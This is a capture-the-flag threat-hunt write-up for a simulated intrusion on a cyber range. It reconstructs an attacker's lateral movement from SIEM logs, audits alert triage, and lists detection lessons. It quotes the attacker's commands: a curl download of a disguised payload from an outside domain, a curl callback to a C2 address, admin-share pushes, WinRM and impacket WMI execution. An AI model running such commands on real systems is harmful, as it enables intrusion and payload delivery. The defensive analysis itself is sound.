# Greenfield Estate Multi-Stage Incident — Hunt Writeup

**Challenge:** Hunt 05 // GF-INC-2026-0517 // Multi-Stage Incident on Multiple Endpoints
**Platform:** LOG(N) Pacific Cyber Range (Skool / hunt.lognpacific.com)
**Analyst:** Rich Vincent (`d3tr0it_z3r0`)
**Date Completed:** 2026-05-16 (hunt close)
**Data Source:** MDE Linux EDR + Sentinel custom tables (`Linux*_CL`, `Windows*_CL`) + MDC Agentless + raw `Syslog` / `SecurityEvent` / `Event`
**Sentinel Workspace:** `LAW-SilentCorridor` — `94b3fda2-abe5-4af9-849a-a8b90d5c17ae` (subscription `cd015a7d-…`, RG `Cyber-Range-2-Admin-SOC`)
**Investigation Window:** 2026-04-30 21:00 UTC → 2026-05-01 04:00 UTC
**Reporting Customer:** Mohammed Sanc, SOC Manager, Greenfield Operations (PHTG-SOC ITSM)
**Master Incident:** Defender XDR `#36663` — 17 correlated alerts, 9 escalated to T2, 9 closed FP
**Final Standing:** **#5 of perfect-score field at 17,745 pts** — tied-top at 17,960 (−215 pts via the Q23 vocab-trap loss)

---

## Executive Summary

At 23:46 UTC on 2026-04-30, the **`sancadmin`** account — already logged in interactively on `GF-DEV01` — pivoted into the Windows side of the Greenfield estate in a tight 35-minute burst. The attack started with an RDP port probe from DEV01 to `10.1.0.133` (GF-WS01), then a successful RDP logon **as `t.harris`** (not `sancadmin`) from DEV01's source IP — a credential the operator had previously harvested. From the Windows foothold, the operator chained `smbclient` admin-share pushes, a `pwsh` / WinRM payload, and an impacket-style `python3 wmi_exec.py` invocation, finally reaching out to **`194.36.110.139:9080`** as a C2 callback.

The Linux side of the attack was the staging arm: the operator wrote a **`helix-sync` systemd service** on `GF-DEV01` (`/usr/local/bin/helix-sync`, with a corresponding `systemctl status helix-sync` confirmation), and downloaded the **`hbsync.exe`** Windows payload via `curl -k -o /tmp/hbsync.exe https://sync.abordsecurity.space/helix-build-agent.exe`. The `helix-sync` / `helix-update` / `helix-build-agent` naming masquerades as a legitimate sync/update agent — the hunt operator's deliberate trust-abuse trap, and the trigger for the merged 6-sub-alert "helix-sync deployment chain" (TKT-007 in the case file).

The handover from T1 to T2 collapsed 17 raw alerts into 9 escalated tickets and 9 closed false-positives. T1's classifications held up on the headline events but missed two important signals: the **`sancadmin` interactive logon was from an "unmanaged or untrusted endpoint"** (TKT-003), which is the deepest evidence that the SOC admin's own account was the compromise vector; and the **closed-FP `LSASS Process Access` (02:25)** sat right next to confirmed wmi_exec activity and should have been re-validated rather than dismissed as `MpCmdRun.exe` routine scan noise.

**Three hosts in active scope, plus indirect touch on the rest of the 7-host estate:**

| Hostname | Role | OS | Touch type |
|---|---|---|---|
| `GF-DEV01` | Ubuntu developer host | Ubuntu | **`sancadmin`** primary foothold + staging (helix-sync, hbsync.exe download) |
| `GF-WS01` | Win11 workstation (10.1.0.133) | Windows 11 | **`t.harris` RDP target** + SMB/WinRM/WMI lateral movement targets |
| `GF-DC01` | Primary DC (`greenfield.local`) | Windows Server | indirect (auth lookups, named in tickets but no direct compromise this window) |
| `GF-DC02` | Secondary DC (`corp.lognpacific.local`) | Windows Server | quiet — domain trust target |
| `GF-SRV01` | Server 2019 file/app — **Sysmon-only, no EDR** | Windows Server | quiet — explicit blind spot per `CHG-2025-0847` |
| `GF-WEB01` | Ubuntu WordPress | Ubuntu | webshell alert at 20:28 (CLOSED-8, pre-window — re-validate) |
| `GF-BKP01` | Veeam backup | — | not in active alert traffic, but the natural next-stage target |

---

## MITRE ATT&CK Kill Chain

| Phase | Technique | ID |
|---|---|---|
| Reconnaissance | Active Scanning: Wordlist / Port Scan (`nc -zv 10.1.0.133 3389`, `… 5985`) | T1595.001 |
| Initial Access | Valid Accounts: Domain Account (`sancadmin` interactive logon from DEV01) | T1078.002 |
| Resource Development | Stage Capabilities: Upload Tool (`curl … hbsync.exe`) | T1608.001 |
| Execution | Command and Scripting Interpreter: Unix Shell (`bash` on DEV01) | T1059.004 |
| Execution | Command and Scripting Interpreter: PowerShell (`pwsh -c "Invoke-Command -ComputerName 10.1.0.133 -Port 5985 …"`) | T1059.001 |
| Execution | Command and Scripting Interpreter: Python (`python3 /tmp/wmi_exec.py`) | T1059.006 |
| Execution | Windows Management Instrumentation (Impacket `wmiexec.py`) | T1047 |
| Persistence | Boot or Logon Initialization Scripts: systemd Service (`helix-sync` unit on DEV01) | T1543.002 |
| Persistence | Account Manipulation: SSH Authorized Keys (TKT-002: `authorized_keys` modification) | T1098.004 |
| Lateral Movement | Remote Services: Remote Desktop Protocol (DEV01 → WS01 as `t.harris`) | T1021.001 |
| Lateral Movement | Remote Services: SMB/Windows Admin Shares (`smbclient //10.1.0.133/C$ … put hbsync.exe`) | T1021.002 |
| Lateral Movement | Remote Services: Windows Remote Management (`pwsh Invoke-Command -Port 5985`) | T1021.006 |
| Defense Evasion | Masquerading: Match Legitimate Name (`helix-sync`, `helix-update`, `helix-build-agent.exe`) | T1036.005 |
| Defense Evasion | Indicator Removal (alerts in scope hint at log noise tuning — see CLOSED-9 service-account scheduled-task baseline) | T1070 |
| Command & Control | Application Layer Protocol: Web Protocols (`curl -I http://194.36.110.139:9080/`) | T1071.001 |
| Command & Control | Ingress Tool Transfer (`curl -k -o /tmp/hbsync.exe https://sync.abordsecurity.space/…`) | T1105 |

---

## Attack Timeline (sancadmin shell history, UTC)

All times sourced from `LinuxShellHistory_CL` on `GF-DEV01` cross-referenced with `WindowsAuth_CL`, `WindowsProcess_CL`, and `LinuxProcess_CL`. The bolded steps were the **chronological order** that Q23 (Cat 05 // Second Pivot — "Name the techniques in the order tried") was asking about. We could not crack Q23's exact vocabulary; the technique sequence below is the closest documentary reconstruction.

| Time | Action | Category |
|---|---|---|
| **23:46:13** | `nc -zv 10.1.0.133 3389` | RDP port probe |
| **23:47:33** | RDP logon **as `t.harris`** to `GF-WS01`, source DEV01 (visible only in `WindowsAuth_CL`, not shell history) | RDP lateral movement |
| 23:59:54 | `sudo chmod +x /usr/local/bin/helix-sync` | Linux persistence (systemd unit prep) |
| 00:00:58 | `ls -la /tmp/helix-sync` | recon / file check |
| 00:01:17 | `sudo chmod +x /usr/local/bin/helix-sync` (re-fired) | Linux persistence |
| 00:02:31 | `sudo systemctl status helix-sync` | Linux persistence verification |
| 00:05:40 | `nc -zv 10.1.0.133 3389` (re-probe) | RDP port probe |
| **00:09:53** | `curl -k -o /tmp/hbsync.exe https://sync.abordsecurity.space/helix-build-agent.exe` | **Stage / ingress tool transfer** |
| 00:12:30 | `smbclient //10.1.0.133/C$ … put hbsync.exe` | **SMB push** (failed — `smbclient` not yet installed) |
| 00:14:22 | `sudo apt update && sudo apt install -y smbclient` | tool install (operator self-bootstrap) |
| 00:14:25 | `smbclient … put` | SMB |
| 00:14:52 | `sudo smbclient … put` | SMB |
| 00:15:31 | `smbclient //10.1.0.133/Users … put` | SMB (different share, after C$ rejection) |
| 00:15:39 | `smbclient -L //10.1.0.133` | SMB enumeration |
| **00:16:36** | `nc -zv 10.1.0.133 5985` | WinRM port probe |
| 00:17:45 | `sudo snap install powershell --classic` | tool install (`pwsh` self-bootstrap) |
| **00:18:06** | `pwsh -c "Invoke-Command -ComputerName 10.1.0.133 -Port 5985 …"` (base64 PS payload) | **WinRM** |
| **00:19:18** | `python3 /tmp/wmi_exec.py` | **WMI (impacket)** |
| 00:21:07 | `curl -I http://194.36.110.139:9080/` | C2 callback / outbound check |

**Confirmed target:** `10.1.0.133` = `GF-WS01` (Win11 workstation, role per `data-dictionary-greenfield`, verified by `WindowsAuth_CL` where `DvcHostname = "GF-WS01"` correlated with `t.harris` logon from DEV01's source IP at 23:47:33).

**Confirmed initial access vector** (per TKT-003): `sancadmin` interactive logon from an "unmanaged or untrusted endpoint" — i.e., the SOC admin's own account was the compromise vector, not the SOC admin person. The operator had `sancadmin`'s credentials and was driving from DEV01 (Ubuntu developer host) inside the estate.

---

## T1 → T2 Handover Audit

T1 merged 17 raw alerts into the master Defender XDR incident `#36663` and triaged into 9 escalated and 9 false-positives. Three of the closed-FP entries are worth re-validating; one is the deepest signal in the case file.

### Escalated tickets (T2 inherited)

| ID | Alert | Mapped to |
|---|---|---|
| TKT-001 | Process launched in the background // `helix-update` | Linux persistence (helix-sync sibling) |
| TKT-002 | Suspicious addition of an SSH key // `authorized_keys` | Persistence: SSH AuthZ Keys |
| TKT-003 | Possible logon from unmanaged or untrusted endpoint // `sancadmin` | **Initial access — the most important signal** |
| TKT-004 | Outbound connection to internal endpoint // `10.1.0.133:3389` | RDP probe + logon |
| TKT-005 | RDP Logon from Non-Baseline Source // `t.harris` | RDP lateral movement (the actual logon) |
| TKT-006 | SMB Admin Share Access // `IPC$` | SMB lateral movement |
| TKT-007 | helix-sync deployment chain // 6 sub-alerts merged | Linux persistence |
| TKT-008 | Hacktool detected (Agentless) // MDC | The `hbsync.exe` binary on disk |
| TKT-009 | Suspicious script launched // `wmi_exec.py` | WMI lateral movement |

### Closed FPs worth a second look

| ID | Alert | T1 rationale | Why the rationale is thin |
|---|---|---|---|
| CLOSED-5 | DNS Query to Suspicious Domain @ 21:50–22:05 | "Baseline traffic. Allowlist incomplete, sent to detection eng" | The query happened **2 hours before the headline alerts** but the same `sancadmin` user account was already logged in. Should be revalidated against `Syslog`/DNS resolver logs for the `sync.abordsecurity.space` domain. |
| CLOSED-7 | LSASS Process Access @ 02:25 | "`MpCmdRun.exe` routine scan" | Time-window-correlated with the C2 callback (00:21) and the operator going quiet — a routine Defender scan logging `LSASS` access right at the tail of the attack is exactly when post-compromise credential access would happen. Confirm `MpCmdRun.exe` parent chain and command line, not just the imageref. |
| CLOSED-8 | Webshell Process Spawn on `GF-WEB01` @ 20:28 | "Azure Guest Config polling. Pre-window, unrelated" | Pre-window means **before** the alert window starts — but the operator was already inside DEV01 by 20:28 (per the DNS alert at 21:50). A webshell on WEB01 reconciles a few un-attributed sub-alerts and is the most plausible initial-access source. |

### Closed FPs that are legitimately FP

CLOSED-1 (DPAPI Master Key Access), CLOSED-2 (Sensitive Credential File Access on Edge cache), CLOSED-3 (Startup Folder Write — signed MS only), CLOSED-4 (Registry Run Key Modification @ first-logon), CLOSED-6 (Suspicious PowerShell from `NT AUTHORITY\SYSTEM` — Defender AV + AMA), and CLOSED-9 (Scheduled Task Created @ 23:05 — service-account periodic maintenance) all hold. T1's classification was defensible.

---

## Environmental Limitations (known issues)

| Issue | Effect on this hunt |
|---|---|
| `CHG-2025-0847` — `GF-SRV01` Sysmon-only, no EDR | SRV01 was a blind spot. The operator could have routed through SRV01 silently and we'd have no `Device*` or `Linux*_CL` telemetry. |
| `TKT-2025-1844` — `m.smith` task failures every 30min on WS01 | Recurring auth noise on the WS01 surface. Easy to mistake for the real `t.harris` RDP logon. |
| `TKT-2025-1611` — helpdesk task failures every 2h on DC01 | Same shape as the `m.smith` noise on DC01. |
| `VPN-OPS-0231` — VPN log retention 24h | Source IP of `sancadmin`'s "unmanaged endpoint" logon (TKT-003) was beyond the 24h window by the time we ran the hunt. We could see the logon happened but not where it came from. |
| `HD-2026-04219` — `sancadmin` password reset queued via Helpdesk | The SOC admin had **requested a password reset**, queued for "start of business." The compromise happened **before** the reset landed. Whoever held the credential knew the reset was coming. |

The `HD-2026-04219` ticket is the most interesting environmental signal: it means the original `sancadmin` credential exposure was known to the SOC admin (otherwise why request a reset?), but the operator already had the credential and acted in the window between exposure and reset.

---

## Hunt Performance Summary

| Metric | Value |
|---|---|
| Flags solved | ~37 / ~38 (Q23 unsolved) |
| Final score | **17,745 pts** |
| Final hunt-rank | **#5 of the field**, tied-top at 17,960 (`thuynh` and `Tiernan Falcon`) |
| Gap to #1 | −215 pts — almost entirely the Q23 200-pt loss |
| Paid hints used | 0 (the iron rule held) |
| Wrong submissions | 100 on Q23 alone (vocab-trap with no example shape) — see below |
| Time at desk | continuous from 14:00 UTC kickoff (May 16) until close |

### The Q23 Vocab Trap (the loss in detail)

Q23 (Cat 05 // Second Pivot — "Technique Inventory") was a 200-pt prose question with no example-shape line, asking for `sancadmin`'s Windows-targeting techniques in chronological order, single-word categories. Across 100 attempts spanning element counts 3–18, single-word vocabulary trees (`stage`, `staging`, `infrastructure`, `ingress`, `transfer`, `drop`, `deploy`, etc.), full MITRE technique IDs (`T1105, T1021.002, T1021.006, T1047`), and tool-name forms (`curl, smbclient, pwsh, python3`), nothing landed.

The platform solve count at close was **~5 of ~150 hunters** — confirming this was vocabulary-trap-class, not a question the field was supposed to solve from public taxonomy alone.

### The rule that came out of Q23 (now memory)

> For vocabulary-trap challenges with no example shape, cap blind attempts at ~15 across the plausible interpretation tree. Beyond that, expected value of each additional attempt is negative — you're burning focus that adjacent high-EV challenges need. The remaining attempts have higher value held in reserve for when new info arrives.

**Holding has value only if you have a forecasted information event.** "Maybe someone will leak the answer in Discord" is not a forecast. The Q23 loss happened because we held the final ~85 attempts waiting for new signal that never came.

This rule **carried directly into the H06 retrospective** and was the discipline that let H07 close at #1 — when the H07 Q04 vocab-trap hit at 14 attempts burned, we **stopped** and waited for the hunt operator's mid-flight clarification, which arrived and unlocked the rest of the field.

---

## Detection / Hunt Implications

1. **`helix-*` naming is a deliberate trust-abuse trap.** `helix-sync`, `helix-update`, and `helix-build-agent.exe` all read as legitimate sync/update agents and slid past T1 review. The lesson for defenders is to **fingerprint sync/update binaries by signing cert and publisher** at install time, not just by name pattern, and to alert on any new `/usr/local/bin/helix-*` or `/etc/systemd/system/*helix*.service` artifacts.

2. **The SOC admin account is always the highest-value target.** TKT-003's "unmanaged endpoint" tag on a `sancadmin` interactive logon should be a Sev-1 alert by default, not part of a 17-alert correlation merge. Greenfield's T1 process treated it as one of nine — T2 had to surface it.

3. **`nc -zv` followed by Impacket-shaped lateral movement is a one-look signature.** A single host firing `nc -zv <ip> 3389`, `nc -zv <ip> 5985`, `nc -zv <ip> 445` in close succession, followed by `smbclient`, `pwsh Invoke-Command`, and `python3 wmi_exec.py` within 30 minutes is the textbook impacket-Greenfield operator. The detection rule writes itself once you've seen it.

4. **Operator self-bootstrap (`apt install smbclient` + `snap install powershell`)** is a tell. Real admins have these tools preinstalled. A user installing protocol-client tools at 00:14 UTC, then using them for SMB and WinRM at 00:18, is rarely the legitimate operator.

5. **The C2 callback to `194.36.110.139:9080`** uses a non-standard port (9080) over plain HTTP. Outbound HTTP to non-443/80 ports from a developer host should be a hunting signal even without IP reputation context.

---

## Carry-Forward (lessons that landed in subsequent hunts)

- **H06 (Signals Before the Noise 2 / PHTG HealthCloud):** the Q23-style vocab-trap reappeared, and the "cap at ~15 attempts" rule held us back from re-burning the same attempt budget. We finished at #1 mid-hunt before the field caught up.
- **H07 (Rocky Clinic OpenEMR):** the workspace-reuse note from H05 (the `LAW-SilentCorridor` workspace housing this hunt) generalised into a "search every visible workspace by theme before assuming a new one exists" rule, which was decisive in H07 (the data was in the reused `LAW-Cyber-Range`, not a new per-hunt workspace).
- **Multi-agent coordination:** H05 was solo. H06 added Hermes-Claude shared notes. H07 codified the pattern into a `huntNN-session-anchor.md` reference file. The Q23 holdback discipline matured into the Q04 (H07) hold-for-clarification discipline.

— `d3tr0it_z3r0`, 2026-05-16
